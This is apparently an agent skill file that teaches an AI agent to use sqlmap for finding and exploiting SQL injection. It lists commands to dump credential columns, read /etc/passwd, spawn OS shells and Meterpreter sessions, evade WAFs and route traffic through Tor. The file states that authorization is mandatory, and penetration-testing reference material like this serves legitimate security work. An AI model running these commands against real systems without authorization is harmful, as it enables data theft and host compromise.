---
name: sqlmap
description: Use this skill whenever a task involves testing for or exploiting SQL injection, probing a URL/parameter/form/cookie for SQLi, dumping a database, enumerating databases/tables/columns/users, extracting credentials from a backend DB, getting a DB or OS shell via injection, reading/writing files through a database, or any use of sqlmap. Trigger on phrases like "test this for SQL injection", "is this parameter injectable", "dump the database", "extract the users table", "enumerate the DBs", "get a shell via SQLi", "exploit this login", "automate SQL injection", or any mention of sqlmap directly — even if the user doesn't name sqlmap, when the task is detecting or exploiting SQL injection.
---

# Sqlmap

## What It Is

Sqlmap is the standard automated SQL-injection tool: it detects injectable parameters in web requests, identifies the backend DBMS, and exploits the flaw to enumerate and dump data, read/write files, run DB queries, or pop an OS shell. It supports boolean-blind, error-based, UNION, stacked-query, time-blind, and inline-query techniques against most major DBMSs.

**Check installed:** `sqlmap --version` (or `which sqlmap`)
**No root required.** Runs as any user. It actively sends crafted HTTP requests to the target — this is an **active, intrusive** test that writes to and reads from the target database.

---

## How It Works

1. **Define the request** — point sqlmap at a URL (`-u`), POST body (`--data`), a saved raw request (`-r`), cookies/headers, or crawled forms.
2. **Detection** — it injects test payloads into each parameter, comparing responses to infer injectability; `--level` and `--risk` widen the payload set.
3. **Fingerprint** — identifies the DBMS (MySQL, MSSQL, Oracle, PostgreSQL, SQLite, etc.) to pick working techniques.
4. **Exploit** — once a parameter is confirmed vulnerable, enumeration/dump/OS-access flags run real extraction queries.
5. **Session caching** — findings are cached under the output dir so re-runs skip re-detection (clear with `--flush-session`).

**Default behavior** (`sqlmap -u <url>`): tests GET parameters at `--level 1 --risk 1` with all techniques, prompting interactively for decisions. Add `--batch` to take every default automatically (required for unattended/agent use).

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — always `sqlmap --batch …` so it never blocks on a prompt. For parsing, add `--output-dir <dir>` and read the dumped CSVs.
- **Privileges:** none (no root). It's an active web attack — confirm authorization before running.
- **Timeouts:** detection on a single param ~10–60s; blind/time-based extraction is **slow** — dumping a large table can take many minutes to hours. Bound with `--threads`, narrow scope (`-D`/`-T`/`-C`, `--start`/`--stop`), and prefer `--technique` to skip slow time-blind when another works.
- **Exit codes:** `0` on normal completion; non-zero on error. Do not treat exit `0` as "vulnerable" — parse stdout for `is vulnerable` / the dumped files.
- **Nothing-found vs failure:** "all tested parameters do not appear to be injectable" with exit `0` = no SQLi found (not a crash). A failure is a connection error, bad request file, or WAF block printed to stderr. WAF/IPS interference often shows as inconsistent responses — try `--tamper` and lower `--threads`.
- **Confirmation string:** `parameter '<X>' is vulnerable` / `the back-end DBMS is <Y>` confirm a finding. Databases appear under `available databases`.
- **Output location:** results/session/dumps default to `~/.local/share/sqlmap/output/<host>/` (older builds: `~/.sqlmap/output/`); dumped tables are written as CSV there. Use `--output-dir` to pin a known path.
- **Cleanup:** `--os-shell`/`--os-pwn`/`--file-write` drop real artifacts (stagers, uploaded files, stacked-query changes) on the target — remove them. Local session/dump files persist in the output dir; delete when done. `--flush-session` clears cached state for a fresh test.
- **Chain output to:** dumped credential hashes → John/Hashcat; `--os-shell`/`--os-pwn` → Metasploit/manual post-ex; discovered hosts/DBs → reporting; combine with nmap/nikto findings of a DB-backed app.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Test a GET parameter | `sqlmap -u 'http://t/page?id=1' --batch` |
| Test a POST parameter | `sqlmap -u 'http://t/login' --data='user=a&pass=b' --batch` |
| Test from a saved raw request | `sqlmap -r request.txt --batch` |
| Test a specific parameter only | add `-p id` |
| Test behind auth | add `--cookie='SES= ...'` or `-H 'Authorization: ...'` |
| Go deeper / more aggressive | add `--level 5 --risk 3` |
| Force the DBMS (skip fingerprint) | add `--dbms=mysql` |
| List databases | add `--dbs` |
| List tables in a DB | `-D <db> --tables` |
| Dump a table | `-D <db> -T <table> --dump` |
| Dump only certain columns | `-D <db> -T users -C user,pass --dump` |
| Grab quick wins (banner, user, dbs) | `--banner --current-user --current-db --is-dba --dbs` |
| Search for a column name everywhere | `--search -C password` |
| Get an interactive DB SQL shell | add `--sql-shell` |
| Get an OS command shell | add `--os-shell` |
| Read a file from the server | `--file-read=/etc/passwd` |
| Evade a WAF | add `--tamper=space2comment --random-agent` |
| Route through a proxy / Tor | `--proxy=http://127.0.0.1:8080` or `--tor --tor-type=SOCKS5` |
| Fresh run, ignore cache | add `--flush-session` |

---

## Target & Request Options

| Flag | Description |
|------|-------------|
| `-u <url>` | Target URL (put the test param in the query, e.g. `?id=1`) |
| `--data <body>` | POST body — its params are tested |
| `-r <file>` | Load a full raw HTTP request (e.g. saved from Burp) |
| `-l <file>` | Parse targets from a Burp/WebScarab proxy log |
| `-m <file>` | Test multiple URLs listed in a file |
| `-g <dork>` | Pull targets from a Google dork |
| `--cookie <c>` | Cookie header (also testable) |
| `-H <header>` | Add/override an HTTP header |
| `--method <m>` | Force HTTP method (GET/POST/PUT…) |
| `--random-agent` | Use a random real-browser User-Agent |
| `-A <ua>` | Set a specific User-Agent |
| `--proxy <url>` | Route through an HTTP/SOCKS proxy |
| `--tor --tor-type=SOCKS5` | Route through Tor |
| `--forms` | Auto-detect and test forms on the page |
| `--crawl <n>` | Crawl the site to depth n for targets |

---

## Detection Tuning

| Flag | Description |
|------|-------------|
| `--level <1-5>` | How many places/payloads to test (5 = cookies, headers, more vectors). Default 1 |
| `--risk <1-3>` | Payload risk; 3 adds heavier/OR-based and potentially destructive tests. Default 1 |
| `-p <param>` | Restrict testing to specific parameter(s) |
| `--skip <param>` | Skip specific parameters |
| `--dbms <name>` | Force the backend DBMS (skip fingerprint) |
| `--os <name>` | Force the backend OS |
| `--prefix` / `--suffix` | Inject custom string before/after the payload |
| `--string` / `--not-string` | Mark a true/false response by a substring |
| `--code <n>` | Mark true response by HTTP status code |
| `--technique <BEUSTQ>` | Limit to chosen techniques (default: all) |
| `--tamper <scripts>` | Apply payload-obfuscation tamper scripts (WAF evasion) |

---

## Injection Techniques (`--technique`)

| Letter | Technique | Notes |
|--------|-----------|-------|
| `B` | Boolean-based blind | Infers data from true/false page differences |
| `E` | Error-based | Fast; needs DB errors surfaced in the response |
| `U` | UNION query | Fast bulk extraction when columns align |
| `S` | Stacked queries | Multiple statements; enables `--os-shell`, writes |
| `T` | Time-based blind | Slowest; uses response delays. Last resort |
| `Q` | Inline queries | Subquery within the original query |

Example: `--technique=BEU` tries boolean, error, and union but skips slow time-based.

---

## Enumeration Options

| Flag | Description |
|------|-------------|
| `-a` / `--all` | Retrieve everything (noisy) |
| `-b` / `--banner` | DBMS banner/version |
| `--current-user` | Current DB user |
| `--current-db` | Current database name |
| `--hostname` | DB server hostname |
| `--is-dba` | Is the current user a DBA? |
| `--users` / `--passwords` | DB users / their password hashes |
| `--privileges` / `--roles` | User privileges / roles |
| `--dbs` | List databases |
| `--tables` | List tables (scope with `-D`) |
| `--columns` | List columns (scope with `-D -T`) |
| `--schema` | Full DB schema |
| `--count` | Row counts per table |
| `--dump` | Dump entries of a table |
| `--dump-all` | Dump every table in every DB |
| `--search` | Search for DBs/tables/columns by name |
| `-D / -T / -C` | Restrict to database / table / column(s) |
| `--where <cond>` | Only rows matching a WHERE condition |
| `--start` / `--stop` | Limit dump to a row range |
| `--exclude-sysdbs` | Skip system databases when dumping |

---

## OS & File Access

These are the most intrusive — they change or read the target host.

| Flag | Description |
|------|-------------|
| `--sql-shell` | Interactive SQL prompt against the DB |
| `--sql-query <q>` | Run a single SQL statement |
| `--os-shell` | Spawn an interactive OS command shell (needs stacked queries / write access) |
| `--os-cmd <cmd>` | Run a single OS command |
| `--os-pwn` | Establish an OOB shell/Meterpreter/VNC |
| `--file-read <path>` | Read a file off the DB server |
| `--file-write <local>` / `--file-dest <remote>` | Upload a local file to the server |

---

## General / Performance

| Flag | Description |
|------|-------------|
| `--batch` | Never prompt — accept defaults (**use for all agent runs**) |
| `--threads <n>` | Concurrent requests (speeds blind extraction; keep modest to avoid WAF) |
| `-o` | Turn on all optimization switches |
| `--flush-session` | Clear cached session and re-test from scratch |
| `--fresh-queries` | Ignore cached query results |
| `--output-dir <dir>` | Where to store session/dump output |
| `--csv-del <char>` | CSV delimiter for dumped data |
| `-v <0-6>` | Verbosity level |
| `--eta` | Show estimated time for blind extraction |

---

## Common Commands

```bash
# Test a GET parameter, non-interactive
sqlmap -u 'http://target.local/page?id=1' --batch

# Test a POST login form
sqlmap -u 'http://target.local/login' --data='username=admin&password=test' --batch

# Test from a Burp-saved raw request (handles auth/cookies/headers for you)
sqlmap -r request.txt --batch

# Deeper test, only the 'id' param, force MySQL
sqlmap -u 'http://target.local/page?id=1' -p id --dbms=mysql --level 5 --risk 3 --batch

# Quick wins once injectable
sqlmap -u 'http://target.local/page?id=1' --batch --banner --current-user --current-db --is-dba

# Enumerate then dump a specific table
sqlmap -u 'http://target.local/page?id=1' --batch --dbs
sqlmap -u 'http://target.local/page?id=1' -D appdb --tables --batch
sqlmap -u 'http://target.local/page?id=1' -D appdb -T users -C username,password --dump --batch

# Search every DB for a password column
sqlmap -u 'http://target.local/page?id=1' --search -C password --batch

# Skip slow time-based; prefer union/error
sqlmap -u 'http://target.local/page?id=1' --technique=BEU --batch

# WAF evasion: tamper + random agent + slower
sqlmap -u 'http://target.local/page?id=1' --tamper=space2comment,between --random-agent --threads 2 --batch

# Route through Burp for inspection
sqlmap -u 'http://target.local/page?id=1' --proxy=http://127.0.0.1:8080 --batch

# Read a file / get an OS shell (intrusive — authorized only)
sqlmap -u 'http://target.local/page?id=1' --file-read=/etc/passwd --batch
sqlmap -u 'http://target.local/page?id=1' --os-shell --batch

# Re-test cleanly, pin output location
sqlmap -u 'http://target.local/page?id=1' --flush-session --output-dir=/tmp/sqlmap_out --batch
```

---

## Caveats

- **Authorization is mandatory and this is intrusive.** Sqlmap actively injects payloads and (with dump/`--os-shell`/`--file-write`) reads, modifies, and executes on the target. Run only against systems you own or have explicit written permission to test — unauthorized use is illegal.
- **`--risk 3` can be destructive.** Higher risk adds OR-based and stacked payloads that may alter or delete data; avoid risk 3 on production unless the engagement explicitly allows it.
- **Blind extraction is slow.** Time-based dumping of big tables takes a long time; scope tightly (`-D/-T/-C`, `--start/--stop`, `--where`) and prefer faster techniques.
- **Loud and detectable.** Hundreds–thousands of crafted requests trip WAFs, IDS, and app logs. `--tamper`/`--random-agent`/low `--threads` help but don't make it stealthy.
- **OS/file access leaves artifacts.** `--os-shell`, `--os-pwn`, and `--file-write` drop stagers/files and may enable risky features on the DB — clean up and note them in reporting.
- **Cached sessions can mislead.** Stale cache may report old results; use `--flush-session`/`--fresh-queries` after the target changes.
- **Handle dumped data carefully.** Output files contain real credentials/PII — store and dispose per engagement rules; never commit them.
